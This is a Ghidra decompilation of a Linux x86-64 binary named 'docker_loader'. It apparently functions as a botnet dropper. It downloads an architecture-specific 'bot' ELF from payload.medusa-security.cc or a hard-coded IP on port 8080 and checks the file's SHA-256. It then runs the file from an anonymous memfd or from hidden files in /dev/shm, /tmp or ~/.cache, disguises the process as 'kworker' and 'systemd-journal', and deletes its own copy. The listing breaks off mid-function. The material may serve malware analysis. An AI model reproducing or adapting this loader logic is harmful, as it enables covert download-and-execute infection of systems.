/*
 * Decompilato con Ghidra 11.4.3
 * Programma: docker_loader
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// ---- FUN_00401000 @ 00401000 ----

undefined8 FUN_00401000(void)

{
  undefined8 in_RAX;
  
  return in_RAX;
}

// ---- FUN_00401040 @ 00401040 ----

undefined8 FUN_00401040(uint param_1,long *param_2)

{
  bool bVar1;
  bool bVar2;
  int iVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  char *pcVar6;
  long lVar7;
  undefined8 uVar8;
  long lVar9;
  long lVar10;
  undefined4 *puVar11;
  int iVar12;
  ulong uVar13;
  char *pcVar14;
  char *pcVar15;
  ulong uVar16;
  long in_FS_OFFSET;
  long local_15b8;
  ulong local_15b0;
  undefined1 *local_15a8;
  undefined8 local_15a0;
  undefined1 local_1598 [32];
  undefined1 local_1578 [32];
  char local_1558 [256];
  undefined1 local_1458 [512];
  char local_1258 [512];
  undefined1 local_1058 [4096];
  long local_58;
  ulong uStack_48;
  undefined1 *puStack_40;
  
  uVar13 = (ulong)param_1;
  FUN_004028b0();
  FUN_004028c0();
  FUN_00412850();
  FUN_0040ecf0();
  pcVar14 = (char *)0x0;
  pcVar15 = "x86_64";
  local_58 = *(long *)(in_FS_OFFSET + 0x28);
  local_15b8 = 0;
  local_15b0 = 0;
  bVar1 = false;
  bVar2 = false;
  uStack_48 = uVar13;
  puStack_40 = &stack0xfffffffffffffff8;
  for (iVar12 = 1; iVar12 < (int)param_1; iVar12 = iVar12 + 1) {
    lVar7 = param_2[iVar12];
    iVar3 = FUN_0040d9c0(lVar7,"--arch");
    if ((iVar3 == 0) && (iVar12 + 1 < (int)param_1)) {
      pcVar15 = (char *)param_2[(long)iVar12 + 1];
LAB_00401116:
      iVar12 = iVar12 + 1;
    }
    else {
      iVar3 = FUN_0040d9c0(lVar7,"--base");
      if ((iVar3 == 0) && (iVar12 + 1 < (int)param_1)) {
        pcVar14 = (char *)param_2[(long)iVar12 + 1];
        goto LAB_00401116;
      }
      iVar3 = FUN_0040d9c0(lVar7,"--keep");
      if (iVar3 == 0) {
        bVar2 = true;
      }
      else {
        iVar3 = FUN_0040d9c0(lVar7,"--memfd");
        if (iVar3 == 0) {
          bVar1 = true;
        }
        else {
          iVar3 = FUN_0040d9c0(lVar7,&DAT_00413122);
          if ((iVar3 == 0) || (iVar3 = FUN_0040d9c0(lVar7,"--verbose"), iVar3 == 0)) {
            DAT_00416124 = 1;
          }
          else {
            iVar3 = FUN_0040d9c0(lVar7,&DAT_0041312f);
            if ((iVar3 == 0) || (iVar3 = FUN_0040d9c0(lVar7,"--help"), iVar3 == 0)) {
              FUN_00409610(PTR_DAT_00415fd0,
                           "usage: %s [--arch ARCH] [--base URL] [--keep] [--memfd] [-v]\n",*param_2
                          );
              uVar8 = 0;
              goto LAB_004015fd;
            }
          }
        }
      }
    }
  }
  pcVar6 = (char *)FUN_004027b0("SORA_PAYLOAD_BASE");
  if ((pcVar6 != (char *)0x0) && (*pcVar6 != '\0')) {
    pcVar14 = pcVar6;
  }
  lVar7 = FUN_004027b0("SORA_ARCH");
  if ((lVar7 != 0) && (pcVar6 = (char *)FUN_004027b0("SORA_ARCH"), *pcVar6 != '\0')) {
    pcVar15 = (char *)FUN_004027b0("SORA_ARCH");
  }
  iVar12 = FUN_00401729("b37eb2ef94c7ebd62383c81781bc7083da6839e35e5adc6f834635d52795cac7",
                        local_1598);
  if (iVar12 != 0) {
    FUN_004017b4("loaders built without SORA_EXPECTED_SHA256");
    goto LAB_004012e2;
  }
  FUN_00409930(local_1458,0x200,"http://%s:%d%s","payload.medusa-security.cc",0x1f90,"/sora");
  FUN_00409930(local_1258,0x200,"http://%s:%d%s","104.105.201.89",0x1f90,"/sora");
  if ((pcVar14 == (char *)0x0) || (*pcVar14 == '\0')) {
    iVar12 = FUN_00401e4a(local_1458,pcVar15,local_1598,&local_15b8);
    if (iVar12 != 0) {
      FUN_004017b4("host download failed, trying IP fallback");
      pcVar14 = local_1258;
      goto LAB_004012d9;
    }
  }
  else {
LAB_004012d9:
    iVar12 = FUN_00401e4a(pcVar14,pcVar15,local_1598,&local_15b8,&local_15b0);
    if (iVar12 != 0) goto LAB_004012e2;
  }
  lVar7 = *param_2;
  lVar9 = FUN_004027b0(&DAT_0041323e);
  if ((((lVar7 != 0) && (lVar7 = FUN_00404800(lVar7,local_1058), lVar7 != 0)) &&
      (lVar7 = FUN_0040dc50(local_1058,0x2f), lVar7 != 0)) && (*(char *)(lVar7 + 1) == '.')) {
    iVar12 = FUN_0040dbb0(local_1058,"/dev/shm/",9);
    if (((iVar12 == 0) || (iVar12 = FUN_0040dbb0(local_1058,"/tmp/",5), iVar12 == 0)) ||
       (iVar12 = FUN_0040dbb0(local_1058,&DAT_00413276,9), iVar12 == 0)) {
LAB_00401402:
      FUN_0040e970(local_1058);
    }
    else if (lVar9 != 0) {
      uVar8 = FUN_0040da80(lVar9);
      iVar12 = FUN_0040dbb0(local_1058,lVar9,uVar8);
      if (iVar12 == 0) goto LAB_00401402;
    }
  }
  uVar13 = local_15b0;
  lVar7 = local_15b8;
  if (bVar1) {
    FUN_0040188e(local_15b8,local_15b0);
  }
  else {
    FUN_0040188e(local_15b8,local_15b0);
    pcVar15 = (char *)FUN_004027b0(&DAT_0041323e);
    if ((pcVar15 == (char *)0x0) || (*pcVar15 == '\0')) {
      local_1558[0] = '\0';
    }
    else {
      FUN_00409930(local_1558,0x100,"%s/.cache",pcVar15);
      FUN_004091d0(local_1558,0x1ed);
    }
    lVar9 = 0;
LAB_00401485:
    do {
      if (lVar9 == 3) {
        if (local_1558[0] == '\0') break;
        pcVar15 = local_1558;
      }
      else {
        pcVar15 = (&PTR_s__dev_shm_00415f40)[lVar9];
        if ((pcVar15 == (char *)0x0) || (*pcVar15 == '\0')) {
          lVar9 = lVar9 + 1;
          goto LAB_00401485;
        }
      }
      uVar4 = FUN_0040e870();
      uVar5 = FUN_0040e6d0(0);
      FUN_00409930(local_1578,0x20,".%08x%04x",uVar5,uVar4);
      uVar16 = 0;
      FUN_00409930(local_1058,0x200,"%s/%s",pcVar15,local_1578);
      iVar12 = FUN_00402aa0(local_1058,0x241,0x1c0);
      if (iVar12 != -1) {
        while ((uVar16 < uVar13 &&
               (lVar10 = FUN_0040e990(iVar12,lVar7 + uVar16,uVar13 - uVar16), 0 < lVar10))) {
          uVar16 = uVar16 + lVar10;
        }
        FUN_0040e730();
        if (uVar16 == uVar13) {
          FUN_004091b0(local_1058,0x1c0);
          if ((!bVar2) && (iVar12 = FUN_00408ec0(), iVar12 == 0)) {
            FUN_0040e910(3);
            FUN_0040e970(local_1058);
            FUN_0040e720(0);
          }
          local_15a0 = 0;
          local_15a8 = local_1058;
          FUN_00408dd0(local_1058,&local_15a8,DAT_00416128);
          puVar11 = (undefined4 *)FUN_00402840();
          uVar8 = FUN_00402890(*puVar11);
          FUN_004017b4("exec failed for %s: %s",local_1058,uVar8);
        }
        FUN_0040e970();
      }
      lVar9 = lVar9 + 1;
    } while (lVar9 != 4);
  }
  thunk_FUN_004030d0(lVar7);
LAB_004012e2:
  uVar8 = 1;
LAB_004015fd:
  if (local_58 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar8;
  }
  FUN_004027a0();
}

// ---- entry @ 00401627 ----

void processEntry entry(void)

{
  FUN_00401640();
  FUN_004026e0(0x401067,*(undefined4 *)register0x00000020,
               (undefined4 *)((long)register0x00000020 + 8),FUN_00401000,FUN_00412b80,0);
  return;
}

// ---- FUN_00401640 @ 00401640 ----

void FUN_00401640(undefined4 *param_1)

{
  FUN_004026e0(0x401067,*param_1,param_1 + 2,FUN_00401000,FUN_00412b80,0);
  return;
}

// ---- FUN_00401670 @ 00401670 ----
void FUN_00401670(void)

{
  return;
}

// ---- FUN_004016a0 @ 004016a0 ----
void FUN_004016a0(void)

{
  return;
}

// ---- FUN_004016e0 @ 004016e0 ----

void FUN_004016e0(void)

{
  if (DAT_00416120 == '\0') {
    if (DAT_00415fe0 != 0) {
      func_0x00000000(PTR_LOOP_00416000);
    }
    FUN_00401670();
    DAT_00416120 = 1;
    return;
  }
  return;
}

// ---- thunk_FUN_004016a0 @ 00401720 ----

void thunk_FUN_004016a0(void)

{
  FUN_004016a0();
  return;
}

// ---- FUN_00401729 @ 00401729 ----

undefined1  [16] FUN_00401729(long param_1,long param_2,undefined8 param_3,undefined8 param_4)

{
  char cVar1;
  char cVar2;
  ulong uVar3;
  undefined8 uVar4;
  long lVar5;
  byte bVar6;
  undefined1 auVar7 [16];
  
  uVar3 = FUN_0040da80();
  if (uVar3 < 0x40) {
LAB_004017ab:
    uVar4 = 0xffffffff;
  }
  else {
    lVar5 = 0;
    do {
      cVar2 = *(char *)(param_1 + lVar5 * 2);
      if ((byte)(cVar2 - 0x30U) < 10) {
        cVar2 = cVar2 + -0x30;
      }
      else if ((byte)(cVar2 + 0x9fU) < 6) {
        cVar2 = cVar2 + -0x57;
      }
      else {
        if (5 < (byte)(cVar2 + 0xbfU)) goto LAB_004017ab;
        cVar2 = cVar2 + -0x37;
      }
      cVar1 = *(char *)(param_1 + 1 + lVar5 * 2);
      if ((byte)(cVar1 - 0x30U) < 10) {
        bVar6 = cVar1 - 0x30;
      }
      else if ((byte)(cVar1 + 0x9fU) < 6) {
        bVar6 = cVar1 + 0xa9;
      }
      else {
        if (5 < (byte)(cVar1 + 0xbfU)) goto LAB_004017ab;
        bVar6 = cVar1 - 0x37;
      }
      *(byte *)(param_2 + lVar5) = cVar2 << 4 | bVar6;
      lVar5 = lVar5 + 1;
    } while (lVar5 != 0x20);
    uVar4 = 0;
  }
  auVar7._8_8_ = param_4;
  auVar7._0_8_ = uVar4;
  return auVar7;
}

// ---- FUN_004017b4 @ 004017b4 ----

void FUN_004017b4(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4,
                 undefined8 param_5,undefined8 param_6,undefined8 param_7,undefined8 param_8,
                 undefined8 param_9,undefined8 param_10,undefined8 param_11,undefined8 param_12,
                 undefined8 param_13,undefined8 param_14)

{
  char in_AL;
  long in_FS_OFFSET;
  undefined4 local_d8;
  undefined4 local_d4;
  undefined1 *local_d0;
  undefined1 *local_c8;
  long local_c0;
  undefined1 local_b8 [8];
  undefined8 local_b0;
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_78;
  undefined8 local_68;
  undefined8 local_58;
  undefined8 local_48;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 local_18;
  
  if (in_AL != '\0') {
    local_88 = param_1;
    local_78 = param_2;
    local_68 = param_3;
    local_58 = param_4;
    local_48 = param_5;
    local_38 = param_6;
    local_28 = param_7;
    local_18 = param_8;
  }
  local_c0 = *(long *)(in_FS_OFFSET + 0x28);
  local_b0 = param_10;
  local_a8 = param_11;
  local_a0 = param_12;
  local_98 = param_13;
  local_90 = param_14;
  if (DAT_00416124 != 0) {
    local_d0 = &stack0x00000008;
    local_c8 = local_b8;
    local_d8 = 8;
    local_d4 = 0x30;
    FUN_0040c910(PTR_DAT_00415fd0,param_9,&local_d8);
    FUN_00409790(10,PTR_DAT_00415fd0);
  }
  if (local_c0 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return;
}

// ---- FUN_0040188e @ 0040188e ----

void FUN_0040188e(long param_1,ulong param_2)

{
  int iVar1;
  long lVar2;
  ulong uVar3;
  long in_FS_OFFSET;
  char *local_40;
  undefined8 local_38;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00404df0(0x13f,"kworker",0);
  if (iVar1 != -1) {
    for (uVar3 = 0; uVar3 < param_2; uVar3 = uVar3 + lVar2) {
      lVar2 = FUN_0040e990(iVar1,param_1 + uVar3,param_2 - uVar3);
      if (lVar2 < 1) {
        if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
          FUN_0040e730(iVar1);
          return;
        }
        goto LAB_00401954;
      }
    }
    FUN_0040e880(iVar1,0,0);
    local_40 = "/usr/lib/systemd/systemd-journal";
    local_38 = 0;
    FUN_00408df0(iVar1,&local_40,DAT_00416128);
    FUN_0040e730(iVar1);
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
LAB_00401954:
  FUN_004027a0();
}

// ---- FUN_00401964 @ 00401964 ----

undefined1 * FUN_00401964(long param_1,ulong *param_2)

{
  int *piVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  ulong uVar6;
  undefined1 *puVar7;
  ulong uVar8;
  long lVar9;
  long lVar10;
  ulong uVar11;
  undefined1 *puVar12;
  undefined4 *puVar13;
  undefined1 *puVar14;
  ulong uVar15;
  ulong uVar16;
  ulong uVar17;
  long in_FS_OFFSET;
  byte bVar18;
  int local_f8c;
  long local_f88;
  int local_f80 [3];
  undefined8 local_f74;
  undefined4 local_f44 [64];
  undefined1 local_e44 [512];
  undefined4 local_c44;
  undefined1 local_c40 [1024];
  undefined1 local_840 [9];
  undefined1 local_837 [2039];
  long local_40;
  
  bVar18 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  *param_2 = 0;
  puVar13 = local_f44;
  for (lVar9 = 0xc1; lVar9 != 0; lVar9 = lVar9 + -1) {
    *puVar13 = 0;
    puVar13 = puVar13 + 1;
  }
  iVar2 = FUN_0040dbb0(param_1,&DAT_00413029,7);
  if (iVar2 == 0) {
    puVar12 = (undefined1 *)(param_1 + 7);
    lVar9 = FUN_0040d820(puVar12,0x2f);
    if (lVar9 == 0) {
      lVar9 = FUN_0040da80(puVar12);
    }
    else {
      lVar9 = lVar9 - (long)puVar12;
    }
    lVar10 = lVar9;
    puVar13 = local_f44;
    if (lVar9 - 1U < 0xff) {
      for (; lVar10 != 0; lVar10 = lVar10 + -1) {
        *(undefined1 *)puVar13 = *puVar12;
        puVar12 = puVar12 + (ulong)bVar18 * -2 + 1;
        puVar13 = (undefined4 *)((long)puVar13 + (ulong)bVar18 * -2 + 1);
      }
      *(undefined1 *)((long)local_f44 + lVar9) = 0;
      local_c44 = 0x1f90;
      puVar12 = (undefined1 *)FUN_0040dc50(local_f44,0x3a);
      if (puVar12 != (undefined1 *)0x0) {
        *puVar12 = 0;
        local_c44 = FUN_0040ccc0(puVar12 + 1);
      }
      FUN_00409930(local_e44,0x200,"%s");
      piVar1 = local_f80 + 2;
      local_f88 = 0;
      piVar5 = piVar1;
      for (lVar9 = 0xc; lVar9 != 0; lVar9 = lVar9 + -1) {
        *piVar5 = 0;
        piVar5 = piVar5 + (ulong)bVar18 * -2 + 1;
      }
      local_f74 = 0x100000002;
      FUN_00409930(local_840,0x10,&DAT_00413031,local_c44);
      iVar2 = FUN_004050a0(local_f44,local_840,piVar1,&local_f88);
      lVar9 = local_f88;
      if (iVar2 == 0) {
        for (; lVar9 != 0; lVar9 = *(long *)(lVar9 + 0x28)) {
          iVar2 = FUN_00408d00(*(undefined4 *)(lVar9 + 4),1,0);
          if (iVar2 != -1) {
            uVar3 = FUN_00402900(iVar2,3,0);
            FUN_00402900(iVar2,4,uVar3 | 0x800);
            iVar4 = FUN_00404fd0(iVar2,*(undefined8 *)(lVar9 + 0x18),*(undefined4 *)(lVar9 + 0x10));
            if ((iVar4 == 0) || (piVar5 = (int *)FUN_00402840(), *piVar5 == 0x73)) {
              local_f80[1] = 4;
              local_f80[0] = iVar2;
              iVar4 = FUN_00409110(local_f80,1,5000);
              if (0 < iVar4) {
                local_f8c = 0;
                local_f80[0] = 4;
                iVar4 = FUN_00405610(iVar2,1,4,&local_f8c,local_f80);
                if (iVar4 == 0 && local_f8c == 0) {
                  FUN_00405000(local_f88);
                  uVar16 = 0;
                  FUN_00409930(local_c40,0x400,
                               "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/7.88.1\r\nAccept: */*\r\nConnection: close\r\n\r\n"
                               ,local_e44,local_f44);
                  uVar6 = FUN_0040da80(local_c40);
                  goto LAB_00401c23;
                }
              }
            }
            FUN_0040e730(iVar2);
          }
        }
        FUN_00405000(local_f88);
      }
    }
  }
  goto LAB_00401bfa;
  while( true ) {
    if (lVar9 == 0) break;
    piVar5 = (int *)FUN_00402840();
    if ((*piVar5 != 0xb) && (*piVar5 != 4)) break;
    local_f74 = CONCAT44(local_f74._4_4_,4);
    local_f80[2] = iVar2;
    iVar4 = FUN_00409110(piVar1,1,5000);
    if (iVar4 < 1) break;
LAB_00401c23:
    if (uVar6 <= uVar16) {
      puVar12 = (undefined1 *)thunk_FUN_00404190(0x10000);
      if (puVar12 != (undefined1 *)0x0) {
        uVar17 = 0xffffffffffffffff;
        uVar6 = 0;
        uVar15 = 0;
        uVar16 = 0x10000;
        goto LAB_00401c97;
      }
      break;
    }
    lVar9 = FUN_00408ae0(iVar2,local_c40 + uVar16,uVar6 - uVar16,0x4000);
    if (0 < lVar9) {
      uVar16 = uVar16 + lVar9;
      goto LAB_00401c23;
    }
  }
LAB_00401d9f:
  FUN_0040e730(iVar2);
  goto LAB_00401bfa;
  while( true ) {
    piVar5 = (int *)FUN_00402840();
    if ((*piVar5 != 0xb) && (*piVar5 != 4)) break;
LAB_00401c97:
    puVar7 = puVar12;
    if (uVar16 < uVar15 + 0x1000) {
      if (uVar16 < 0x800000) {
        uVar16 = uVar16 * 2;
        puVar7 = (undefined1 *)thunk_FUN_0040fa30(puVar12,uVar16);
        if (puVar7 != (undefined1 *)0x0) goto LAB_00401ccb;
LAB_00401d97:
        thunk_FUN_004030d0(puVar12);
        goto LAB_00401d9f;
      }
      break;
    }
LAB_00401ccb:
    local_f74 = CONCAT44(local_f74._4_4_,1);
    local_f80[2] = iVar2;
    iVar4 = FUN_00409110(piVar1,1,5000);
    if (iVar4 < 1) break;
    lVar9 = FUN_00406ed0(iVar2,puVar7 + uVar15,uVar16 - uVar15,0);
    puVar12 = puVar7;
    if (-1 < lVar9) {
      if (lVar9 == 0) break;
      uVar15 = uVar15 + lVar9;
      if ((uVar6 == 0) && (lVar9 = FUN_0040d5e0(puVar7,uVar15,"\r\n\r\n"), lVar9 != 0)) {
        uVar6 = (lVar9 - (long)puVar7) + 4;
        uVar8 = 0x7ff;
        if (uVar6 < 0x800) {
          uVar8 = uVar6;
        }
        puVar14 = local_840;
        for (uVar11 = uVar8 & 0xffffffff; uVar11 != 0; uVar11 = uVar11 - 1) {
          *puVar14 = *puVar7;
          puVar7 = puVar7 + (ulong)bVar18 * -2 + 1;
          puVar14 = puVar14 + (ulong)bVar18 * -2 + 1;
        }
        local_840[uVar8] = 0;
        iVar4 = FUN_0040ccc0(local_837);
        if (iVar4 != 200) goto LAB_00401d97;
        lVar9 = FUN_0040d7b0(local_840,"\r\nContent-Length:");
        if (lVar9 != 0) {
          uVar17 = FUN_0040cdc0(lVar9 + 0x11);
        }
      }
      goto LAB_00401c97;
    }
  }
  FUN_0040e730(iVar2);
  if (((uVar6 != 0) && (uVar6 < uVar15)) &&
     ((uVar15 = uVar15 - uVar6, 0x800000 < uVar17 || (uVar17 == uVar15)))) {
    FUN_0040e252(puVar7,puVar7 + uVar6,uVar15);
    *param_2 = uVar15;
    goto LAB_00401e1d;
  }
  thunk_FUN_004030d0(puVar7);
LAB_00401bfa:
  puVar7 = (undefined1 *)0x0;
LAB_00401e1d:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return puVar7;
}

// ---- FUN_00401e4a @ 00401e4a ----

undefined8
FUN_00401e4a(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 *param_4,
            ulong *param_5)

{
  int iVar1;
  char *pcVar2;
  undefined8 uVar3;
  char *pcVar4;
  long in_FS_OFFSET;
  ulong local_790;
  ulong local_788;
  undefined1 local_780 [32];
  undefined1 local_760 [32];
  undefined1 local_740 [256];
  undefined1 local_640 [512];
  undefined1 local_440 [1024];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_00409930(local_740,0x100,"/%s/sha256",param_2);
  FUN_00409930(local_640,0x200,"/%s/bot",param_2);
  FUN_00409930(local_440,0x400,&DAT_004130b0,param_1,local_740);
  pcVar2 = (char *)FUN_00401964(local_440,&local_790);
  if (pcVar2 == (char *)0x0) {
LAB_00401f47:
    FUN_00409930(local_440,0x400,&DAT_004130b0,param_1,local_640);
    FUN_004017b4("downloading %s",local_440);
    pcVar2 = (char *)FUN_00401964(local_440,&local_788);
    if (pcVar2 != (char *)0x0) {
      if ((((local_788 < 4) || (*pcVar2 != '\x7f')) || (pcVar2[1] != 'E')) ||
         ((pcVar2[2] != 'L' || (pcVar2[3] != 'F')))) {
        pcVar4 = "not an ELF: %s";
      }
      else {
        FUN_00402369(pcVar2,local_788,local_760);
        uVar3 = FUN_0040d1c0(local_760,param_3,0x20);
        if ((int)uVar3 == 0) {
          *param_4 = pcVar2;
          *param_5 = local_788;
          goto LAB_00402013;
        }
        pcVar4 = "bad sha256 for %s";
      }
      goto LAB_00401fc1;
    }
  }
  else {
    if (0xff < local_790) {
      local_790 = 0xff;
    }
    pcVar2[local_790] = '\0';
    iVar1 = FUN_00401729(pcVar2,local_780);
    if (iVar1 != 0) {
LAB_00401f3f:
      thunk_FUN_004030d0(pcVar2);
      goto LAB_00401f47;
    }
    iVar1 = FUN_0040d1c0(local_780,param_3,0x20);
    if (iVar1 == 0) goto LAB_00401f3f;
    pcVar4 = "checksum mismatch for %s";
LAB_00401fc1:
    FUN_004017b4(pcVar4,local_440);
    thunk_FUN_004030d0(pcVar2);
  }
  uVar3 = 0xffffffff;
LAB_00402013:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar3;
}

// ---- FUN_0040203d @ 0040203d ----

void FUN_0040203d(uint *param_1,long param_2)

{
  int *piVar1;
  int *piVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  long lVar10;
  uint *puVar11;
  uint *puVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  long in_FS_OFFSET;
  uint local_140 [64];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  lVar10 = 0;
  do {
    *(uint *)((long)local_140 + lVar10) =
         (uint)*(byte *)(param_2 + lVar10) << 0x18 | (uint)*(byte *)(param_2 + 1 + lVar10) << 0x10 |
         (uint)*(byte *)(param_2 + 3 + lVar10) | (uint)*(byte *)(param_2 + 2 + lVar10) << 8;
    lVar10 = lVar10 + 4;
  } while (lVar10 != 0x40);
  puVar11 = local_140;
  do {
    uVar3 = puVar11[0xe];
    uVar18 = puVar11[1];
    puVar12 = puVar11 + 1;
    puVar11[0x10] =
         ((uVar3 << 0xf | uVar3 >> 0x11) ^ (uVar3 << 0xd | uVar3 >> 0x13) ^ uVar3 >> 10) +
         *puVar11 + puVar11[9] +
         ((uVar18 >> 7 | uVar18 << 0x19) ^ (uVar18 << 0xe | uVar18 >> 0x12) ^ uVar18 >> 3);
    puVar11 = puVar12;
  } while (local_140 + 0x30 != puVar12);
  lVar10 = 0;
  uVar18 = param_1[3];
  uVar6 = param_1[5];
  uVar14 = param_1[6];
  uVar17 = param_1[7];
  uVar3 = param_1[4];
  uVar7 = param_1[1];
  uVar16 = param_1[2];
  uVar9 = *param_1;
  do {
    uVar5 = uVar9;
    uVar15 = uVar16;
    uVar16 = uVar7;
    uVar4 = uVar3;
    uVar13 = uVar14;
    uVar14 = uVar6;
    piVar2 = (int *)((long)local_140 + lVar10);
    piVar1 = (int *)((long)&DAT_004133c0 + lVar10);
    lVar10 = lVar10 + 4;
    iVar8 = ((uVar4 >> 0xb | uVar4 << 0x15) ^ (uVar4 >> 6 | uVar4 << 0x1a) ^
            (uVar4 << 7 | uVar4 >> 0x19)) + *piVar2 + *piVar1 + (~uVar4 & uVar13 ^ uVar4 & uVar14) +
            uVar17;
    uVar3 = iVar8 + uVar18;
    uVar9 = ((uVar16 ^ uVar15) & uVar5 ^ uVar16 & uVar15) +
            ((uVar5 >> 0xd | uVar5 << 0x13) ^ (uVar5 >> 2 | uVar5 << 0x1e) ^
            (uVar5 << 10 | uVar5 >> 0x16)) + iVar8;
    uVar18 = uVar15;
    uVar6 = uVar4;
    uVar17 = uVar13;
    uVar7 = uVar5;
  } while (lVar10 != 0x100);
  *param_1 = *param_1 + uVar9;
  param_1[1] = param_1[1] + uVar5;
  param_1[2] = param_1[2] + uVar16;
  param_1[3] = param_1[3] + uVar15;
  param_1[4] = param_1[4] + uVar3;
  param_1[5] = param_1[5] + uVar4;
  param_1[6] = param_1[6] + uVar14;
  param_1[7] = param_1[7] + uVar13;
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
  FUN_004027a0();
}

// ---- FUN_00402236 @ 00402236 ----

undefined8 FUN_00402236(long param_1,undefined1 *param_2,long param_3,undefined8 param_4)

{
  undefined1 *puVar1;
  uint uVar2;
  int iVar3;
  
  puVar1 = param_2 + param_3;
  for (; param_2 != puVar1; param_2 = param_2 + 1) {
    uVar2 = *(uint *)(param_1 + 0x68);
    iVar3 = uVar2 + 1;
    *(int *)(param_1 + 0x68) = iVar3;
    *(undefined1 *)(param_1 + 0x28 + (ulong)uVar2) = *param_2;
    if (iVar3 == 0x40) {
      FUN_0040203d(param_1,param_1 + 0x28);
      *(long *)(param_1 + 0x20) = *(long *)(param_1 + 0x20) + 0x200;
      *(undefined4 *)(param_1 + 0x68) = 0;
    }
  }
  return param_4;
}

// ---- FUN_0040228b @ 0040228b ----

undefined8 FUN_0040228b(uint *param_1,undefined1 *param_2,undefined8 param_3)

{
  uint uVar1;
  ulong uVar2;
  int iVar3;
  long lVar4;
  uint *puVar5;
  byte bVar6;
  
  bVar6 = 0;
  uVar1 = param_1[0x1a];
  uVar2 = (ulong)(uVar1 + 1);
  *(undefined1 *)((long)param_1 + (ulong)uVar1 + 0x28) = 0x80;
  lVar4 = uVar2 + (long)param_1;
  if (uVar1 < 0x38) {
    for (; (int)uVar2 != 0x38; uVar2 = (ulong)((int)uVar2 + 1)) {
      *(undefined1 *)(lVar4 + 0x28) = 0;
      lVar4 = lVar4 + 1;
    }
  }
  else {
    for (; (uint)uVar2 < 0x40; uVar2 = (ulong)((uint)uVar2 + 1)) {
      *(undefined1 *)(lVar4 + 0x28) = 0;
      lVar4 = lVar4 + 1;
    }
    FUN_0040203d(param_1,param_1 + 10);
    puVar5 = param_1 + 10;
    for (lVar4 = 0xe; lVar4 != 0; lVar4 = lVar4 + -1) {
      *puVar5 = 0;
      puVar5 = puVar5 + (ulong)bVar6 * -2 + 1;
    }
  }
  uVar2 = *(long *)(param_1 + 8) + (ulong)uVar1 * 8;
  *(ulong *)(param_1 + 8) = uVar2;
  *(ulong *)(param_1 + 0x18) =
       uVar2 >> 0x38 | (uVar2 & 0xff000000000000) >> 0x28 | (uVar2 & 0xff0000000000) >> 0x18 |
       (uVar2 & 0xff00000000) >> 8 | (uVar2 & 0xff000000) << 8 | (uVar2 & 0xff0000) << 0x18 |
       (uVar2 & 0xff00) << 0x28 | uVar2 << 0x38;
  FUN_0040203d(param_1,param_1 + 10);
  iVar3 = 0x18;
  do {
    bVar6 = (byte)iVar3;
    *param_2 = (char)(*param_1 >> (bVar6 & 0x1f));
    param_2[4] = (char)(param_1[1] >> (bVar6 & 0x1f));
    param_2[8] = (char)(param_1[2] >> (bVar6 & 0x1f));
    param_2[0xc] = (char)(param_1[3] >> (bVar6 & 0x1f));
    param_2[0x10] = (char)(param_1[4] >> (bVar6 & 0x1f));
    param_2[0x14] = (char)(param_1[5] >> (bVar6 & 0x1f));
    param_2[0x18] = (char)(param_1[6] >> (bVar6 & 0x1f));
    iVar3 = iVar3 + -8;
    param_2[0x1c] = (char)(param_1[7] >> (bVar6 & 0x1f));
    param_2 = param_2 + 1;
  } while (iVar3 != -8);
  return param_3;
}

// ---- FUN_00402369 @ 00402369 ----

void FUN_00402369(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  long in_FS_OFFSET;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_80;
  undefined8 local_78;
  undefined8 local_70;
  undefined4 local_28;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  local_28 = 0;
  local_90 = 0xbb67ae856a09e667;
  local_88 = 0xa54ff53a3c6ef372;
  local_80 = 0x9b05688c510e527f;
  local_70 = 0;
  local_78 = 0x5be0cd191f83d9ab;
  FUN_00402236(&local_90,param_1,param_2);
  FUN_0040228b(&local_90,param_3);
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return;
}

// ---- FUN_00402420 @ 00402420 ----
void FUN_00402420(long *param_1,char *param_2)

{
  char cVar1;
  long lVar2;
  ulong *puVar3;
  char *pcVar4;
  long lVar5;
  ulong uVar6;
  byte *pbVar7;
  byte local_158 [6];
  byte abStack_152 [26];
  ulong local_138 [31];
  char *local_40;
  long local_38;
  
  puVar3 = local_138;
  for (lVar5 = 0x26; lVar5 != 0; lVar5 = lVar5 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  if (*param_1 == 0) {
    lVar5 = 8;
  }
  else {
    lVar5 = 0;
    do {
      lVar2 = lVar5;
      lVar5 = lVar2 + 1;
    } while (param_1[lVar5] != 0);
    lVar5 = lVar2 * 8 + 0x10;
  }
  DAT_00416168 = (ulong *)(lVar5 + (long)param_1);
  uVar6 = *DAT_00416168;
  puVar3 = DAT_00416168 + 1;
  if (uVar6 == 0) {
    _DAT_00416150 = 0;
    local_138[6] = 0;
  }
  else {
    do {
